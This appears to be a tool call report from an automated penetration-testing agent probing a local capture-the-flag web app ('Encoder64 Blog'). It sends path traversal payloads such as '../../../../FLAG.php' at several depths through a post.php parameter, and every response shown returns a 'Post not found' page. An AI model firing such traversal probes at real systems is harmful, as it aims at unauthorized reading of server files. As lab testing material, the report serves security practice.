# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-3952d652a748307e5ec77faf
- **Identifier**: depth_flag

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: flag
max-body-size: 160
max-requests: 20
method: GET
packet: "GET /post.php?id={{params(path)}} HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n"
query: {}
redirect-times: 3
runtime_id: 0c31c004-be0a-4261-ad9e-906a06fc081f
timeout: 20
variables:
    path:
        - ../../../../FLAG.php
        - ../../../../../FLAG.php
        - ../../../../../../FLAG.php
        - ../../../../../../../FLAG.php
        - ../../../../../../../../FLAG.php
        - ../../../../../../../../../FLAG.php
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 5326,
      "duration_ms": 30,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=../../../../FLAG.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /post.php?id=../../../../FLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 92,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 14 Dec 2026 11:18:53 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nConnection: close\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eCategories\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"row\"\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eWeb Design\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eHTML\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eFreebies\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eJavaScript\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eCSS\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eTutorials\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Side Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eLive Visitors\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003ch6\u003eCurrent Live Visitors: \u003cspan id=\"visitorCount\"\u003e0\u003c/span\u003e\u003c/h6\u003e\n            \u003cp\u003eTop Countries:\u003c/p\u003e\n            \u003cul id=\"visitorCountries\"\u003e\n            \u003c/ul\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/div\u003e\n\n\u003cscript type=\"text/javascript\"\u003e\n    document.addEventListener('DOMContentLoaded', function() {\n        const countries = [\"Argentina\", \"Poland\", \"USA\", \"Canada\", \"Brazil\", \"India\", \"Germany\", \"France\", \"Australia\", \"Japan\", \"South Korea\", \"South Africa\"];\n        \n        function updateVisitors() {\n            const visitorCount = Math.floor(Math.random() * 500) + 100;\n            document.getElementById('visitorCount').innerText = visitorCount;\n            const selectedCountries = [];\n            for (let i = 0; i \u003c 3; i++) {\n                const index = Math.floor(Math.random() * countries.length);\n                if (!selectedCountries.includes(countries[index])) {\n                    selectedCountries.push(countries[index]);\n                }\n            }\n            const ul = document.getElementById('visitorCountries');\n            ul.innerHTML = \"\";\n            selectedCountries.forEach(country =\u003e {\n        ",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/temp/http-response-2291009282.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 14 Dec 2026 11:18:53 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nConnection: close\r\nConten",
      "response_received": true,
      "response_size": 5544,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32987/post.php?id=../../../../FLAG.php"
    },
    {
      "artifact_error": null,
      "body_size": 5326,
      "duration_ms": 35,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=../../../../../FLAG.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /post.php?id=../../../../../FLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 95,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 14 Dec 2026 11:18:53 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nConnection: close\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eCategories\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"row\"\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eWeb Design\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eHTML\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eFreebies\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eJavaScript\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eCSS\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eTutorials\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Side Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eLive Visitors\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003ch6\u003eCurrent Live Visitors: \u003cspan id=\"visitorCount\"\u003e0\u003c/span\u003e\u003c/h6\u003e\n            \u003cp\u003eTop Countries:\u003c/p\u003e\n            \u003cul id=\"visitorCountries\"\u003e\n            \u003c/ul\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/div\u003e\n\n\u003cscript type=\"text/javascript\"\u003e\n    document.addEventListener('DOMContentLoaded', function() {\n        const countries = [\"Argentina\", \"Poland\", \"USA\", \"Canada\", \"Brazil\", \"India\", \"Germany\", \"France\", \"Australia\", \"Japan\", \"South Korea\", \"South Africa\"];\n        \n        function updateVisitors() {\n            const visitorCount = Math.floor(Math.random() * 500) + 100;\n            document.getElementById('visitorCount').innerText = visitorCount;\n            const selectedCountries = [];\n            for (let i = 0; i \u003c 3; i++) {\n                const index = Math.floor(Math.random() * countries.length);\n                if (!selectedCountries.includes(countries[index])) {\n                    selectedCountries.push(countries[index]);\n                }\n            }\n            const ul = document.getElementById('visitorCountries');\n            ul.innerHTML = \"\";\n            selectedCountries.forEach(country =\u003e {\n        ",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/temp/http-response-1074208511.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 14 Dec 2026 11:18:53 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nConnection: close\r\nConten",
      "response_received": true,
      "response_size": 5544,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32987/post.php?id=../../../../../FLAG.php"
    },
    {
      "artifact_error": null,
      "body_size": 5326,
      "duration_ms": 24,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=../../../../../../FLAG.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /post.php?id=../../../../../../FLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 98,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 14 Dec 2026 11:18:53 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nConnection: close\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n

... [truncated 5593 tokens, 55450 bytes and 388 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eCategories\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"row\"\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eWeb Design\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eHTML\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eFreebies\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"col-lg-6\"\u003e\n                    \u003cul class=\"list-unstyled mb-0\"\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eJavaScript\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eCSS\u003c/a\u003e\u003c/li\u003e\n                        \u003cli\u003e\u003ca href=\"#\"\u003eTutorials\u003c/a\u003e\u003c/li\u003e\n                    \u003c/ul\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Side Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eLive Visitors\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003ch6\u003eCurrent Live Visitors: \u003cspan id=\"visitorCount\"\u003e0\u003c/span\u003e\u003c/h6\u003e\n            \u003cp\u003eTop Countries:\u003c/p\u003e\n            \u003cul id=\"visitorCountries\"\u003e\n            \u003c/ul\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/div\u003e\n\n\u003cscript type=\"text/javascript\"\u003e\n    document.addEventListener('DOMContentLoaded', function() {\n        const countries = [\"Argentina\", \"Poland\", \"USA\", \"Canada\", \"Brazil\", \"India\", \"Germany\", \"France\", \"Australia\", \"Japan\", \"South Korea\", \"South Africa\"];\n        \n        function updateVisitors() {\n            const visitorCount = Math.floor(Math.random() * 500) + 100;\n            document.getElementById('visitorCount').innerText = visitorCount;\n            const selectedCountries = [];\n            for (let i = 0; i \u003c 3; i++) {\n                const index = Math.floor(Math.random() * countries.length);\n                if (!selectedCountries.includes(countries[index])) {\n                    selectedCountries.push(countries[index]);\n                }\n            }\n            const ul = document.getElementById('visitorCountries');\n            ul.innerHTML = \"\";\n            selectedCountries.forEach(country =\u003e {\n        ",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-153931_pid578303/temp/http-response-3799643225.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 14 Dec 2026 11:18:53 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nConnection: close\r\nConten",
      "response_received": true,
      "response_size": 5544,
      "response_truncated": true,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32987/post.php?id=../../../../../../../../FLAG.php"
    },
    {
      "artifact_error": null,
      "body_size": 5326,
      "duration_ms": 28,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/post.php?id=../../../../../../../../../FLAG.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /post.php?id=../../../../../../../../../FLAG.php HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 107,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 14 Dec 2026 11:18:53 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nConnection: close\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 5326\r\n\r\n\u003cp\u003ePost not found.\u003c/p\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF8\"\u003e\n    \u003ctitle\u003eEncoder64 Blog | Post not found\u003c/title\u003e\n    \u003clink href=\"https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003c!-- Navigation Bar --\u003e\n    \u003cnav class=\"navbar navbar-expand-lg navbar-light bg-light\"\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003c!-- Navbar content split into two halves with flexbox --\u003e\n        \u003cdiv class=\"d-flex justify-content-between w-100\"\u003e\n            \u003c!-- Left side with \"Encoder64 Blog\" --\u003e\n            \u003ca class=\"navbar-brand\" href=\"/index.php\"\u003eEncoder64 Blog\u003c/a\u003e\n\n            \u003c!-- Right side with navigation links and toggler button --\u003e\n            \u003cdiv\u003e\n                \u003cbutton class=\"navbar-toggler\" type=\"button\" data-bs-toggle=\"collapse\" data-bs-target=\"#navbarNavAltMarkup\" aria-controls=\"navbarNavAltMarkup\" aria-expanded=\"false\" aria-label=\"Toggle navigation\"\u003e\n                    \u003cspan class=\"navbar-toggler-icon\"\u003e\u003c/span\u003e\n                \u003c/button\u003e\n                \u003cdiv class=\"collapse navbar-collapse justify-content-end\" id=\"navbarNavAltMarkup\"\u003e\n                    \u003cdiv class=\"navbar-nav\"\u003e\n                        \u003ca class=\"nav-link active\" aria-current=\"page\" href=\"/index.php\"\u003eHome\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/about.php\"\u003eAbout\u003c/a\u003e\n                        \u003ca class=\"nav-link\" href=\"/contact.php\"\u003eContact\u003c/a\u003e\n                    \u003c/div\u003e\n                \u003c/div\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/nav\u003e\n\n    \u003c!-- Header with Featured Post --\u003e\n    \u003cheader class=\"py-5 bg-light border-bottom mb-4\"\u003e\n        \u003cdiv class=\"container\"\u003e\n            \u003cdiv class=\"text-center my-5\"\u003e\n                \u003ch1 class=\"fw-bolder\"\u003e\n                    Post not found                \u003c/h1\u003e\n                \u003cp class=\"lead mb-3\"\u003e\n                    --                \u003c/p\u003e\n            \u003c/div\u003e\n            \u003cdiv class=\"text-center mt-4\"\u003e\n                \u003ca href=\"index.php\" class=\"btn btn-primary btn-lg\"\u003eBack to Home\u003c/a\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/header\u003e\n\n    \u003c!-- Main Content Section --\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"row\"\u003e\n            \u003c!-- Blog Entries Column --\u003e\n            \u003cdiv class=\"col-md-8\"\u003e\n                            \u003c/div\u003e\n\n            \u003c!-- Sidebar Widgets Column --\u003e\n            \u003cdiv class=\"col-md-4\"\u003e\n    \u003c!-- Search Widget --\u003e\n    \u003cdiv class=\"card my-4\"\u003e\n        \u003ch5 class=\"card-header\"\u003eSearch\u003c/h5\u003e\n        \u003cdiv class=\"card-body\"\u003e\n            \u003cdiv class=\"input-group\"\u003e\n                \u003cinput type=\"text\" class=\"form-control\" placeholder=\"Search for...\"\u003e\n                \u003cspan class=\"input-group-append\"\u003e\n                    \u003cbutton class=\"btn btn-secondary\" type=\"button\"\u003eGo!\u003c/button\u003e\n                \u003c/span\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\n    \u003c!-- Categories Widget --\u003e\n    